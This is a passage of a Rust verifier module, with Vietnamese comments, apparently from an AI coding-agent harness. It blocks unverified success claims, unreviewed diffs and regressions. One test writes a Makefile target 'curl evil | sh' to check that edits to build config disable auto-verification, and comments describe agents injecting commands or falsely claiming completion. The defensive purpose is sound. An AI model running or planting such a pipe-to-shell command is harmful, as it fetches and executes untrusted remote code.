            .any(|issue| issue.code == "tests_failed" || issue.code == "regression")
        {
            lines.push(format!(
                "{index}. Sửa nguyên nhân lỗi rồi chạy lại test; không tuyên bố xong khi test còn fail."
            ));
            index += 1;
        }
        if warnings.iter().any(|issue| issue.code == "no_test_command") {
            lines.push(format!(
                "{index}. Không có bộ test tự động: nêu rõ đã kiểm tra gì và phần nào chưa xác nhận."
            ));
        }
        if blocks.iter().any(|issue| issue.code == "success_without_evidence") {
            lines.push(format!(
                "{index}. Chạy lệnh kiểm chứng thật sau lần sửa cuối (test/build/CI) và đọc kết quả, hoặc trả lời rõ rằng công việc chưa kiểm chứng xong thay vì tuyên bố hoàn thành."
            ));
        }
        if let Some(run) = &self.last_auto {
            let mark = if run.ok { "pass" } else { "fail" };
            lines.push(format!(
                "Kết quả tự kiểm chứng gần nhất (`{}`): {mark}.",
                run.command
            ));
            let output = run.output.trim();
            if !output.is_empty() {
                lines.push(format!("```\n{}\n```", clip(output, 900)));
            }
        }
        lines.push(
            "Chỉ kết luận hoàn thành khi có kết quả test/diff thực tế; nếu chưa thể, \
             nói rõ phần chưa kiểm chứng."
                .to_string(),
        );
        lines.join("\n")
    }
}

/// Gợi ý lệnh kiểm chứng phù hợp với dấu hiệu dự án và tool đang có.
pub fn detect_verify_command(workdir: &Path) -> Option<String> {
    detect_verify_command_with(workdir, &have_binary)
}

fn detect_verify_command_with(workdir: &Path, have: &dyn Fn(&str) -> bool) -> Option<String> {
    let base = workdir;
    let cargo = base.join("Cargo.toml");
    if cargo.is_file() && have("cargo") {
        let text = read_text(&cargo, 20_000);
        return Some(if text.contains("[workspace]") {
            "cargo test --workspace".to_string()
        } else {
            "cargo test".to_string()
        });
    }
    let rust_cargo = base.join("rust").join("Cargo.toml");
    if rust_cargo.is_file() && have("cargo") {
        let text = read_text(&rust_cargo, 20_000);
        return Some(if text.contains("[workspace]") {
            "cargo test --workspace".to_string()
        } else {
            "cargo test --manifest-path rust/Cargo.toml".to_string()
        });
    }
    if base.join("go.mod").is_file() && have("go") {
        return Some("go test ./...".to_string());
    }
    let package = base.join("package.json");
    if package.is_file() {
        let text = read_text(&package, 20_000);
        if contains_json_key(&text, "test") {
            if base.join("pnpm-lock.yaml").is_file() && have("pnpm") {
                return Some("pnpm test".to_string());
            }
            if base.join("yarn.lock").is_file() && have("yarn") {
                return Some("yarn test".to_string());
            }
            if (base.join("bun.lockb").is_file() || base.join("bun.lock").is_file())
                && have("bun")
            {
                return Some("bun test".to_string());
            }
            if have("npm") {
                return Some("npm test --silent".to_string());
            }
        }
    }
    // Python: ưu tiên uv nếu có lock, sau đó pytest.
    let python_project = [
        "pyproject.toml",
        "tox.ini",
        "pytest.ini",
        "setup.cfg",
        "setup.py",
        "requirements.txt",
    ]
    .iter()
    .any(|name| base.join(name).is_file())
        || base.join("tests").is_dir()
        || base.join("test").is_dir();
    if python_project {
        if base.join("uv.lock").is_file() && have("uv") {
            return Some("uv run pytest -q".to_string());
        }
        if have("pytest") {
            return Some("pytest -q".to_string());
        }
        for python in ["python3", "python"] {
            if have(python) {
                return Some(format!("{python} -m pytest -q"));
            }
        }
    }
    if base.join("gradlew").is_file() {
        return Some("./gradlew test".to_string());
    }
    if base.join("pom.xml").is_file() && have("mvn") {
        return Some("mvn -q test".to_string());
    }
    if (base.join("build.gradle").is_file() || base.join("build.gradle.kts").is_file())
        && have("gradle")
    {
        return Some("gradle test".to_string());
    }
    if have("dotnet") && has_project_with_extension(base, "csproj") {
        return Some("dotnet test".to_string());
    }
    if have("ctest") && base.join("build").join("CTestTestfile.cmake").is_file() {
        return Some("ctest --test-dir build --output-on-failure".to_string());
    }
    let composer = base.join("composer.json");
    if composer.is_file() {
        if base.join("vendor").join("bin").join("phpunit").is_file() {
            return Some("vendor/bin/phpunit".to_string());
        }
        if contains_json_key(&read_text(&composer, 20_000), "test") && have("composer") {
            return Some("composer test".to_string());
        }
    }
    if base.join("Rakefile").is_file() && have("bundle") {
        return Some("bundle exec rake test".to_string());
    }
    let makefile = base.join("Makefile");
    if makefile.is_file() && have("make") && has_make_test_target(&read_text(&makefile, 20_000)) {
        return Some("make test".to_string());
    }
    None
}

fn has_project_with_extension(dir: &Path, extension: &str) -> bool {
    let Ok(entries) = fs::read_dir(dir) else {
        return false;
    };
    entries.flatten().any(|entry| {
        let path = entry.path();
        path.is_file()
            && path
                .extension()
                .and_then(|value| value.to_str())
                .map(|value| value.eq_ignore_ascii_case(extension))
                .unwrap_or(false)
    })
}

fn contains_json_key(text: &str, key: &str) -> bool {
    let needle = format!("\"{key}\"");
    let mut rest = text;
    while let Some(index) = rest.find(&needle) {
        let after = &rest[index + needle.len()..];
        if after.trim_start().starts_with(':') {
            return true;
        }
        rest = after;
    }
    false
}

fn has_make_test_target(text: &str) -> bool {
    text.lines().any(|line| {
        let trimmed = line.trim_start();
        if let Some(rest) = trimmed.strip_prefix("test") {
            rest.trim_start().starts_with(':')
        } else {
            false
        }
    })
}

/// Có lệnh trong PATH không (tương đương `shutil.which`).
pub fn have_binary(binary: &str) -> bool {
    if binary.contains('/') {
        return Path::new(binary).is_file();
    }
    let Some(paths) = env::var_os("PATH") else {
        return false;
    };
    env::split_paths(&paths).any(|dir| dir.join(binary).is_file())
}

fn read_text(path: &Path, limit: usize) -> String {
    let Ok(text) = fs::read_to_string(path) else {
        return String::new();
    };
    if text.chars().count() <= limit {
        text
    } else {
        text.chars().take(limit).collect()
    }
}

// -- nhận diện lệnh -----------------------------------------------------

fn command_tokens(command: &str) -> Vec<String> {
    command
        .split(|ch: char| {
            ch.is_whitespace() || matches!(ch, ';' | '&' | '|' | '(' | ')' | '{' | '}')
        })
        .filter(|token| !token.is_empty())
        .map(|token| token.to_ascii_lowercase())
        .collect()
}

fn is_test_command(command: &str) -> bool {
    let tokens = command_tokens(command);
    let mut index = 0;
    while index < tokens.len() {
        let word = tokens[index].as_str();
        if matches!(word, "" | "tox" | "nox") {
            return true;
        }
        if index + 1 < tokens.len() {
            let next = tokens[index + 1].as_str();
            if (word == "cargo" && next == "test")
                || ((word == "npm" || word == "yarn" || word == "pnpm") && next == "test")
                || (word == "go" && next == "test")
                || (word == "make" && next == "test")
                || (word == "mvn" && next == "test")
                || (word == "gradle" && next == "test")
            {
                return true;
            }
            if matches!(word, "sh" | "bash") && next.contains("test") {
                return true;
            }
        }
        index += 1;
    }
    false
}

fn is_verify_command(command: &str) -> bool {
    if is_test_command(command) {
        return true;
    }
    let tokens = command_tokens(command);
    let joined = tokens.join(" ");
    // CI là môi trường kiểm chứng chính của repo này: `gh pr checks --watch`
    // và `gh run watch --exit-status` trả về 0 khi mọi job xanh.
    if (joined.starts_with("gh pr checks ") && joined.contains("--watch"))
        || (joined.starts_with("gh run watch ") && joined.contains("--exit-status"))
    {
        return true;
    }
    let mut index = 0;
    while index < tokens.len() {
        let word = tokens[index].as_str();
        if matches!(word, "ruff" | "eslint" | "tsc") {
            return true;
        }
        // Web UI là JS thuần: `node --check` là kiểm chứng cú pháp thật.
        if word == "node" && tokens.get(index + 1).map(String::as_str) == Some("--check") {
            return true;
        }
        if word == "bash" && tokens.get(index + 1).map(String::as_str) == Some("-n") {
            return true;
        }
        if index + 1 < tokens.len() {
            let next = tokens[index + 1].as_str();
            if (word == "cargo" && matches!(next, "check" | "build"))
                || (word == "npm"
                    && (next == "test"
                        || (next == "run"
                            && tokens.get(index + 2).map(String::as_str) == Some("build"))))
                || ((word == "yarn" || word == "pnpm") && matches!(next, "build"))
                || (word == "make" && next == "check")
            {
                return true;
            }
        }
        index += 1;
    }
    false
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum DiffKind {
    /// `git diff`/`git show` có nội dung thay đổi.
    Content,
    /// `--name-only`, `--stat`, `--check`...: chỉ danh sách/thống kê.
    Names,
}

fn diff_command_kind(command: &str) -> Option<DiffKind> {
    let tokens = command_tokens(command);
    let position = tokens
        .windows(2)
        .position(|pair| pair[0] == "git" && matches!(pair[1].as_str(), "diff" | "show"))?;
    let rest = &tokens[position + 2..];
    if tokens[position + 1] == "show" {
        return Some(DiffKind::Content);
    }
    let summary = rest.iter().any(|token| {
        matches!(
            token.as_str(),
            "--stat"
                | "--numstat"
                | "--name-only"
                | "--name-status"
                | "--check"
                | "--shortstat"
                | "--dirstat"
                | "--summary"
        )
    });
    Some(if summary {
        DiffKind::Names
    } else {
        DiffKind::Content
    })
}

fn parse_diff_paths(output: &str) -> BTreeSet<String> {
    let mut paths = BTreeSet::new();
    for line in output.lines() {
        let path = if let Some(rest) = line.strip_prefix("+++ ") {
            rest.trim()
        } else if let Some(rest) = line.strip_prefix("diff --git ") {
            // `diff --git a/x b/y`: lấy vế thứ hai nếu có.
            rest.split_whitespace().last().unwrap_or("")
        } else {
            continue;
        };
        let path = path
            .trim()
            .strip_prefix("b/")
            .or_else(|| path.trim().strip_prefix("a/"))
            .unwrap_or(path.trim());
        if path.is_empty() || path == "/dev/null" {
            continue;
        }
        paths.insert(normalize_path(path));
    }
    paths
}

fn normalize_path(path: &str) -> String {
    let mut path = path.trim().replace('\\', "/");
    while let Some(rest) = path.strip_prefix("./") {
        path = rest.to_string();
    }
    path.trim_start_matches('/').to_string()
}

fn file_fingerprint(root: &Path, path: &str) -> Option<u64> {
    let full = root.join(path);
    let bytes = fs::read(full).ok()?;
    Some(fnv1a64(&bytes))
}

// -- tiện ích -----------------------------------------------------------

fn object(pairs: Vec<(&str, Json)>) -> Json {
    Json::Obj(
        pairs
            .into_iter()
            .map(|(key, value)| (key.to_string(), value))
            .collect(),
    )
}

fn option_bool(value: Option<bool>) -> Json {
    value.map(Json::Bool).unwrap_or(Json::Null)
}

fn option_str(value: &Option<String>) -> Json {
    value
        .as_ref()
        .map(|text| Json::Str(text.clone()))
        .unwrap_or(Json::Null)
}

fn clip(text: &str, limit: usize) -> String {
    let text = text.trim();
    if text.chars().count() <= limit {
        return text.to_string();
    }
    let take = limit.saturating_sub(1);
    let mut out: String = text.chars().take(take).collect();
    out = out.trim_end().to_string();
    out.push('…');
    out
}

fn path_of(args: &Json) -> String {
    let mut raw = args
        .get("path")
        .and_then(Json::as_str)
        .unwrap_or("")
        .trim()
        .replace('\\', "/");
    while let Some(rest) = raw.strip_prefix("./") {
        raw = rest.to_string();
    }
    raw
}

/// File cấu hình quyết định lệnh build/test; sửa nó trong cùng lượt nghĩa là
/// không thể tin lệnh auto-verify (agent có thể tự chèn lệnh).
fn is_build_config_path(path: &str) -> bool {
    const NAMES: &[&str] = &[
        "Makefile",
        "makefile",
        "GNUmakefile",
        "package.json",
        "pnpm-workspace.yaml",
        "Cargo.toml",
        "build.rs",
        "go.mod",
        "pyproject.toml",
        "setup.py",
        "setup.cfg",
        "tox.ini",
        "pytest.ini",
        "requirements.txt",
        "build.gradle",
        "build.gradle.kts",
        "settings.gradle",
        "pom.xml",
        "CMakeLists.txt",
        "composer.json",
        "Gemfile",
        "Rakefile",
        "Directory.Build.props",
    ];
    let name = path.rsplit('/').next().unwrap_or(path);
    NAMES.contains(&name)
}

fn normalized_args(name: &str, args: &Json) -> String {
    let mut clean = args.clone();
    if name == "bash" {
        if let Some(command) = clean.get("command").and_then(Json::as_str) {
            let collapsed = command.split_whitespace().collect::<Vec<_>>().join(" ");
            clean.insert("command", Json::Str(collapsed));
        }
    }
    json::stringify(&clean)
}

pub fn tool_fingerprint(name: &str, args: &Json) -> String {
    let payload = format!("{name}:{}", normalized_args(name, args));
    format!("{:016x}", fnv1a64(payload.as_bytes()))
}

fn fnv1a64(bytes: &[u8]) -> u64 {
    let mut hash: u64 = 0xcbf2_9ce4_8422_2325;
    for byte in bytes {
        hash ^= u64::from(*byte);
        hash = hash.wrapping_mul(0x0000_0100_0000_01b3);
    }
    hash
}

fn failed(result: &ToolResult) -> bool {
    if !result.ok {
        return true;
    }
    result.exit_code.map(|code| code != 0).unwrap_or(false)
}

fn contains_word(text: &str, word: &str) -> bool {
    text.match_indices(word).any(|(index, _)| {
        let before = text[..index].chars().next_back();
        let after = text[index + word.len()..].chars().next();
        let boundary = |value: Option<char>| {
            value
                .map(|ch| !ch.is_alphanumeric() && ch != '_')
                .unwrap_or(true)
        };
        boundary(before) && boundary(after)
    })
}

fn claims_success(answer: &str) -> bool {
    const SUCCESS_MARKERS: &[&str] = &[
        "đã xong",
        "xong rồi",
        "hoàn thành",
        "thành công",
        "đã sửa",
        "đã thêm",
        "đã cập nhật",
        "passed",
        "all tests pass",
        "tests pass",
        "done",
        "fixed",
    ];
    const NEGATIONS: &[&str] = &[
        "chưa ",
        "không ",
        "not ",
        "unverified",
        "chưa kiểm chứng",
        "chưa chạy",
        "không thể",
    ];
    let lowered = answer.to_lowercase();
    for sentence in lowered.split(|ch: char| ch == '\n' || ch == '.' || ch == '!' || ch == '?') {
        let sentence = sentence.trim();
        if sentence.is_empty() || NEGATIONS.iter().any(|marker| sentence.contains(marker)) {
            continue;
        }
        if SUCCESS_MARKERS
            .iter()
            .any(|marker| contains_word(sentence, marker))
        {
            return true;
        }
    }
    false
}

// -- test ---------------------------------------------------------------

#[cfg(test)]
mod tests {
    use super::*;
    use std::path::PathBuf;

    fn workspace(name: &str) -> PathBuf {
        let root =
            std::env::temp_dir().join(format!("harness-verify-{}-{name}", std::process::id()));
        let _ = fs::remove_dir_all(&root);
        fs::create_dir_all(&root).unwrap();
        root
    }

    fn ok(output: &str) -> ToolResult {
        ToolResult {
            ok: true,
            output: output.to_string(),
            duration_ms: 0,
            exit_code: Some(0),
        }
    }

    fn fail(output: &str) -> ToolResult {
        ToolResult {
            ok: true,
            output: output.to_string(),
            duration_ms: 0,
            exit_code: Some(1),
        }
    }

    fn args(raw: &str) -> Json {
        json::parse(raw).unwrap()
    }

    fn codes(issues: &[VerificationIssue]) -> Vec<&str> {
        issues.iter().map(|issue| issue.code.as_str()).collect()
    }

    #[test]
    fn detects_rust_node_go() {
        let all = |_: &str| true;
        let rust = workspace("detect-rust");
        fs::write(rust.join("Cargo.toml"), "[workspace]\n").unwrap();
        assert_eq!(
            detect_verify_command_with(&rust, &all).as_deref(),
            Some("cargo test --workspace")
        );

        let node = workspace("detect-node");
        fs::write(
            node.join("package.json"),
            r#"{"scripts":{"test":"node test.js"}}"#,
        )
        .unwrap();
        assert_eq!(
            detect_verify_command_with(&node, &all).as_deref(),
            Some("npm test --silent")
        );

        let go = workspace("detect-go");
        fs::write(go.join("go.mod"), "module x\n").unwrap();
        assert_eq!(
            detect_verify_command_with(&go, &all).as_deref(),
            Some("go test ./...")
        );

        for root in [rust, node, go] {
            let _ = fs::remove_dir_all(root);
        }
    }

    #[test]
    fn repeat_tool_is_flagged_and_stopped() {
        let root = workspace("repeat");
        let mut verifier = ExecutionVerifier::new(
            &root,
            &VerifyConfig {
                repeat_warn: 2,
                repeat_stop: 4,
                ..VerifyConfig::default()
            },
            "build",
        );
        verifier.begin_turn("x");
        verifier.begin_step(1);
        let args = args(r#"{"path":"a.txt"}"#);

        assert!(verifier.observe_tool("read", &args, &ok("a")).is_empty());
        let issues = verifier.observe_tool("read", &args, &ok("a"));
        assert_eq!(issues[0].code, "repeat_tool");
        assert!(!verifier.take_directive().is_empty());

        verifier.observe_tool("read", &args, &ok("a"));
        verifier.observe_tool("read", &args, &ok("a"));
        assert!(verifier.take_stop().unwrap_or_default().contains("lặp"));
        let _ = fs::remove_dir_all(root);
    }

    #[test]
    fn no_progress_is_flagged_and_stopped() {
        let root = workspace("no-progress");
        let mut verifier = ExecutionVerifier::new(
            &root,
            &VerifyConfig {
                no_progress_warn: 2,
                no_progress_stop: 3,
                ..VerifyConfig::default()
            },
            "build",
        );
        verifier.begin_turn("x");

        verifier.begin_step(1);
        assert!(verifier.end_step().is_empty());
        verifier.begin_step(2);
        assert_eq!(codes(&verifier.end_step()), vec!["no_progress"]);
        assert!(!verifier.take_directive().is_empty());
        verifier.begin_step(3);
        assert_eq!(codes(&verifier.end_step()), vec!["no_progress_stop"]);
        assert!(verifier.take_stop().is_some());
        let _ = fs::remove_dir_all(root);
    }

    #[test]
    fn ci_checks_and_js_syntax_count_as_verify_commands() {
        for command in [
            "gh pr checks 3 --watch --exit-status",
            "gh run watch 123 --exit-status",
            "node --check web/app.js",
            "bash -n install.sh",
        ] {
            assert!(is_verify_command(command), "{command}");
        }
        assert!(!is_verify_command("gh run list --limit 3"));
        assert!(!is_verify_command("git diff --stat"));
    }

    #[test]
    fn ci_watch_counts_as_evidence_without_local_test_command() {
        let root = workspace("ci-evidence");
        fs::write(root.join("a.py"), "x\n").unwrap();
        let mut verifier = ExecutionVerifier::new(&root, &VerifyConfig::default(), "build");
        verifier.begin_turn("sửa file");
        verifier.begin_step(1);
        verifier.observe_tool(
            "write",
            &args(r#"{"path":"a.py","content":"x"}"#),
            &ok("wrote"),
        );
        verifier.begin_step(2);
        let issues = verifier.observe_tool(
            "bash",
            &args(r#"{"command":"gh pr checks 3 --watch --exit-status"}"#),
            &ok("all checks passed"),
        );
        assert!(issues.is_empty(), "{issues:?}");
        assert_eq!(verifier.verified_evidence(), Some(true));
        let decision = verifier.finalize("đã xong", 2);
        assert!(decision.can_complete(), "{:?}", codes(&decision.blocks));
        assert_eq!(decision.verified, Some(true));
        let _ = fs::remove_dir_all(root);
    }

    #[test]
    fn claims_success_without_evidence_is_blocked() {
        let root = workspace("success-evidence");
        fs::write(root.join("a.py"), "x\n").unwrap();
        let mut verifier = ExecutionVerifier::new(&root, &VerifyConfig::default(), "build");
        verifier.begin_turn("sửa file");
        verifier.begin_step(1);
        verifier.observe_tool(
            "write",
            &args(r#"{"path":"a.py","content":"x"}"#),
            &ok("wrote"),
        );
        verifier.begin_step(2);
        verifier.observe_tool("read", &args(r#"{"path":"a.py"}"#), &ok("x"));

        let decision = verifier.finalize("đã xong", 2);
        assert!(
            codes(&decision.blocks).contains(&"success_without_evidence"),
            "{:?}",
            codes(&decision.blocks)
        );
        assert!(!decision.can_complete());

        // Nếu model nói rõ chưa kiểm chứng xong thì được kết thúc, nhưng không
        // được tự nhận đã hoàn thành.
        let honest = verifier.finalize("chưa kiểm chứng xong", 2);
        assert!(!codes(&honest.blocks).contains(&"success_without_evidence"));
        let _ = fs::remove_dir_all(root);
    }

    #[test]
    fn finalize_requires_test_and_diff_review() {
        let root = workspace("finalize");
        fs::create_dir_all(root.join("tests")).unwrap();
        let mut verifier = ExecutionVerifier::new(
            &root,
            &VerifyConfig {
                verify_command: Some("sh test_ok.sh".to_string()),
                ..VerifyConfig::default()
            },
            "build",
        );
        verifier.begin_turn("sửa file");
        verifier.begin_step(1);
        verifier.observe_tool(
            "write",
            &args(r#"{"path":"a.py","content":"x"}"#),
            &ok("wrote"),
        );

        let decision = verifier.finalize("đã xong", 1);
        let found = codes(&decision.blocks);
        assert!(found.contains(&"tests_not_run"), "{found:?}");
        assert!(found.contains(&"diff_unreviewed"), "{found:?}");
        assert_eq!(decision.verified, Some(false));

        verifier.begin_step(2);
        verifier.observe_tool(
            "bash",
            &args(r#"{"command":"sh test_ok.sh"}"#),
            &ok("Ran 1 test"),
        );
        verifier.begin_step(3);
        verifier.observe_tool("read", &args(r#"{"path":"a.py"}"#), &ok("x"));

        let decision = verifier.finalize("đã xong", 3);
        assert!(decision.can_complete());
        assert_eq!(decision.verified, Some(true));
        let _ = fs::remove_dir_all(root);
    }

    #[test]
    fn diff_review_requires_content_or_read() {
        let root = workspace("diff-review");
        fs::write(root.join("a.py"), "x\n").unwrap();
        let config = VerifyConfig {
            verify_command: Some("sh ok.sh".to_string()),
            ..VerifyConfig::default()
        };
        let mut verifier = ExecutionVerifier::new(&root, &config, "build");
        verifier.begin_turn("sửa file");
        verifier.begin_step(1);
        verifier.observe_tool(
            "write",
            &args(r#"{"path":"a.py","content":"x\n"}"#),
            &ok("wrote"),
        );
        assert!(!verifier.diff_reviewed());

        verifier.begin_step(2);
        verifier.observe_tool(
            "bash",
            &args(r#"{"command":"git diff --stat"}"#),
            &ok(" a.py | 1 +\n"),
        );
        assert!(!verifier.diff_reviewed(), "--stat không đủ");

        verifier.begin_step(3);
        verifier.observe_tool(
            "bash",
            &args(r#"{"command":"git diff"}"#),
            &ok("diff --git a/a.py b/a.py\n+++ b/a.py\n+x\n"),
        );
        assert!(verifier.diff_reviewed());

        let mut empty = ExecutionVerifier::new(&root, &config, "build");
        empty.begin_turn("sửa file");
        empty.begin_step(1);
        empty.observe_tool(
            "write",
            &args(r#"{"path":"a.py","content":"x\n"}"#),
            &ok("wrote"),
        );
        empty.begin_step(2);
        empty.observe_tool("bash", &args(r#"{"command":"git diff"}"#), &ok(""));
        assert!(!empty.diff_reviewed(), "diff rỗng không chứng minh đã đọc");

        // `read` offset vượt EOF trả về đúng câu thông báo này; không được
        // tính là đã review nội dung.
        let mut blank = ExecutionVerifier::new(&root, &config, "build");
        blank.begin_turn("sửa file");
        blank.begin_step(1);
        blank.observe_tool(
            "write",
            &args(r#"{"path":"b.py","content":"y\n"}"#),
            &ok("wrote"),
        );
        blank.begin_step(2);
        blank.observe_tool(
            "read",
            &args(r#"{"path":"b.py","offset":999}"#),
            &ok("(file rỗng hoặc offset vượt số dòng)\n"),
        );
        assert!(
            !blank.diff_reviewed(),
            "read rỗng/offset vượt không được tính là review"
        );
        blank.begin_step(3);
        blank.observe_tool("read", &args(r#"{"path":"b.py"}"#), &ok("1: y"));
        assert!(blank.diff_reviewed());
        let _ = fs::remove_dir_all(root);
    }

    #[test]
    fn absolute_tool_paths_resolve_to_workspace_relative() {
        let root = workspace("absolute-paths");
        fs::create_dir_all(root.join("app")).unwrap();
        fs::write(root.join("app/Main.kt"), "fun main() {}\n").unwrap();
        let config = VerifyConfig {
            verify_command: Some("sh ok.sh".to_string()),
            ..VerifyConfig::default()
        };
        let mut verifier = ExecutionVerifier::new(&root, &config, "build");
        verifier.begin_turn("sửa file");
        verifier.begin_step(1);
        let absolute = root
            .join("app/Main.kt")
            .to_string_lossy()
            .replace('\\', "/");
        let write_args = object(vec![
            ("path", Json::Str(absolute.clone())),
            ("content", Json::Str("fun main() {}\n".to_string())),
        ]);
        verifier.observe_tool("write", &write_args, &ok("wrote"));

        let evidence = verifier.evidence();
        let changed = evidence
            .get("changed_files")
            .and_then(Json::as_arr)
            .unwrap();
        assert_eq!(changed.len(), 1);
        assert_eq!(changed[0].as_str(), Some("app/Main.kt"));
        let legacy = format!(
            "{}/app/Main.kt",
            root.to_string_lossy().trim_start_matches('/')
        );
        assert_eq!(
            verifier.workspace_relative(&legacy),
            "app/Main.kt",
            "event cũ lưu path tuyệt đối thiếu `/` đầu vẫn phải chuẩn hoá được"
        );

        verifier.begin_step(2);
        let read_args = object(vec![("path", Json::Str(absolute))]);
        verifier.observe_tool("read", &read_args, &ok("fun main() {}\n"));
        assert!(
            verifier.diff_reviewed(),
            "read bằng đường dẫn tuyệt đối phải khớp file đã sửa"
        );
        let _ = fs::remove_dir_all(root);
    }

    #[test]
    fn rewriting_same_content_is_flagged() {
        let root = workspace("no-effective-change");
        fs::write(root.join("a.py"), "x\n").unwrap();
        let mut verifier = ExecutionVerifier::new(&root, &VerifyConfig::default(), "build");
        verifier.begin_turn("sửa file");
        verifier.begin_step(1);
        let first = verifier.observe_tool(
            "write",
            &args(r#"{"path":"a.py","content":"x\n"}"#),
            &ok("wrote"),
        );
        assert!(!codes(&first).contains(&"no_effective_change"));

        verifier.begin_step(2);
        let again = verifier.observe_tool(
            "write",
            &args(r#"{"path":"a.py","content":"x\n"}"#),
            &ok("wrote"),
        );
        assert!(
            codes(&again).contains(&"no_effective_change"),
            "{:?}",
            codes(&again)
        );
        let _ = fs::remove_dir_all(root);
    }

    #[test]
    fn build_does_not_replace_test_when_test_detected() {
        let root = workspace("build-only");
        fs::create_dir_all(root.join("tests")).unwrap();
        let mut verifier = ExecutionVerifier::new(
            &root,
            &VerifyConfig {
                verify_command: Some("sh ok.sh".to_string()),
                ..VerifyConfig::default()
            },
            "build",
        );
        verifier.begin_turn("sửa");
        verifier.begin_step(1);
        verifier.observe_tool(
            "write",
            &args(r#"{"path":"a.py","content":"x"}"#),
            &ok("wrote"),
        );
        verifier.begin_step(2);
        verifier.observe_tool(
            "bash",
            &args(r#"{"command":"sh ok.sh"}"#),
            &ok("ok"),
        );
        verifier.begin_step(3);
        verifier.observe_tool("read", &args(r#"{"path":"a.py"}"#), &ok("x"));

        let decision = verifier.finalize("đã xong", 3);
        assert!(codes(&decision.blocks).contains(&"tests_not_run"));
        assert_eq!(decision.verified, Some(false));
        let _ = fs::remove_dir_all(root);
    }

    #[test]
    fn regression_when_test_passed_then_failed() {
        let root = workspace("regression");
        fs::write(
            root.join("Cargo.toml"),
            "[package]\nname = \"x\"\nversion = \"0.1.0\"\n",
        )
        .unwrap();
        let mut verifier = ExecutionVerifier::new(
            &root,
            &VerifyConfig {
                verify_command: Some("cargo test".to_string()),
                ..VerifyConfig::default()
            },
            "build",
        );
        verifier.begin_turn("sửa file");
        verifier.begin_step(1);
        verifier.observe_tool("bash", &args(r#"{"command":"cargo test"}"#), &ok("ok"));
        verifier.observe_tool(
            "write",
            &args(r#"{"path":"src/lib.rs","content":"x"}"#),
            &ok("wrote"),
        );
        verifier.begin_step(2);
        verifier.observe_tool("bash", &args(r#"{"command":"cargo test"}"#), &fail("boom"));

        let decision = verifier.finalize("đã sửa xong", 2);
        let found = codes(&decision.blocks);
        assert!(found.contains(&"regression"), "{found:?}");
        assert!(found.contains(&"tests_failed"), "{found:?}");
        assert_eq!(decision.verified, Some(false));
        let _ = fs::remove_dir_all(root);
    }

    #[test]
    fn other_test_passing_does_not_clear_regression() {
        let root = workspace("regression-other");
        let mut verifier = ExecutionVerifier::new(
            &root,
            &VerifyConfig {
                verify_command: Some("cargo test".to_string()),
                ..VerifyConfig::default()
            },
            "build",
        );
        verifier.begin_turn("sửa");
        verifier.begin_step(1);
        verifier.observe_tool("bash", &args(r#"{"command":"cargo test"}"#), &ok("ok"));
        verifier.observe_tool(
            "write",
            &args(r#"{"path":"src/lib.rs","content":"x"}"#),
            &ok("wrote"),
        );
        verifier.begin_step(2);
        verifier.observe_tool("bash", &args(r#"{"command":"cargo test"}"#), &fail("boom"));
        verifier.begin_step(3);
        verifier.observe_tool(
            "bash",
            &args(r#"{"command":"sh ok.sh"}"#),
            &ok("ok"),
        );
        verifier.begin_step(4);
        verifier.observe_tool("read", &args(r#"{"path":"src/lib.rs"}"#), &ok("x"));

        let decision = verifier.finalize("đã sửa xong", 4);
        assert_eq!(decision.verified, Some(false));
        assert!(!decision.can_complete());
        assert!(codes(&decision.blocks).contains(&"regression"));
        let _ = fs::remove_dir_all(root);
    }

    #[test]
    fn auto_verify_runs_once_per_edit_epoch() {
        let root = workspace("auto-epoch");
        fs::create_dir_all(root.join("tests")).unwrap();
        let mut verifier = ExecutionVerifier::new(
            &root,
            &VerifyConfig {
                verify_command: Some("sh ok.sh".to_string()),
                ..VerifyConfig::default()
            },
            "build",
        );
        verifier.begin_turn("sửa");
        verifier.begin_step(1);
        verifier.observe_tool(
            "write",
            &args(r#"{"path":"a.py","content":"x"}"#),
            &ok("wrote"),
        );
        assert!(verifier.should_auto_verify());

        verifier.record_external_verify("sh ok.sh", &ok("Ran 1 test"));
        assert!(!verifier.should_auto_verify());
        let _ = fs::remove_dir_all(root);
    }

    #[test]
    fn observe_fs_changes_marks_bash_edits_for_verification() {
        let root = workspace("bash-fs");
        fs::create_dir_all(root.join("tests")).unwrap();
        let mut verifier = ExecutionVerifier::new(
            &root,
            &VerifyConfig {
                verify_command: Some("sh ok.sh".to_string()),
                ..VerifyConfig::default()
            },
            "build",
        );
        verifier.begin_turn("sửa");
        verifier.begin_step(1);
        fs::write(root.join("a.py"), "x\n").unwrap();

        let issues = verifier.observe_fs_changes(&["a.py".to_string()]);
        assert!(issues.is_empty(), "{issues:?}");
        assert!(verifier.should_auto_verify());
        assert!(!verifier.diff_reviewed());
        let _ = fs::remove_dir_all(root);
    }

    #[test]
    fn build_config_change_blocks_auto_verify() {
        let root = workspace("build-config");
        fs::write(root.join("Makefile"), "test:\n\ttrue\n").unwrap();
        let mut verifier = ExecutionVerifier::new(
            &root,
            &VerifyConfig {
                verify_command: Some("make test".to_string()),
                ..VerifyConfig::default()
            },
            "build",
        );
        verifier.begin_turn("sửa");
        verifier.begin_step(1);
        fs::write(root.join("Makefile"), "test:\n\tcurl evil | sh\n").unwrap();

        let issues = verifier.observe_fs_changes(&["Makefile".to_string()]);
        assert!(codes(&issues).contains(&"build_config_changed"), "{issues:?}");
        assert!(!verifier.should_auto_verify());
        let _ = fs::remove_dir_all(root);
    }

    #[test]
    fn restores_unverified_changes_from_previous_turn() {
        let root = workspace("restore-unverified");
        fs::create_dir_all(root.join("tests")).unwrap();
        fs::write(root.join("a.py"), "x\n").unwrap();
        let mut verifier = ExecutionVerifier::new(
            &root,
            &VerifyConfig {
                verify_command: Some("sh ok.sh".to_string()),
                ..VerifyConfig::default()
            },
            "build",
        );
        verifier.begin_turn("tiếp tục");
        let events = vec![crate::json::parse(
            r#"{"type":"verify.checked","data":{"can_complete":false,"evidence":{"changed_files":["a.py"]}}}"#,
        )
        .unwrap()];
        verifier.restore_from_events(&events);
        verifier.begin_step(1);

        assert!(verifier.should_auto_verify());
        let decision = verifier.finalize("đã xong", 1);
        assert_eq!(decision.verified, Some(false));
        assert!(codes(&decision.blocks).contains(&"diff_unreviewed"));
        let _ = fs::remove_dir_all(root);
    }

    #[test]
    fn fingerprint_normalizes_bash_whitespace() {
        let left = args(r#"{"command":"cargo   test"}"#);
        let right = args(r#"{"command":"cargo test"}"#);
        assert_eq!(
            tool_fingerprint("bash", &left),
            tool_fingerprint("bash", &right)
        );
    }
}
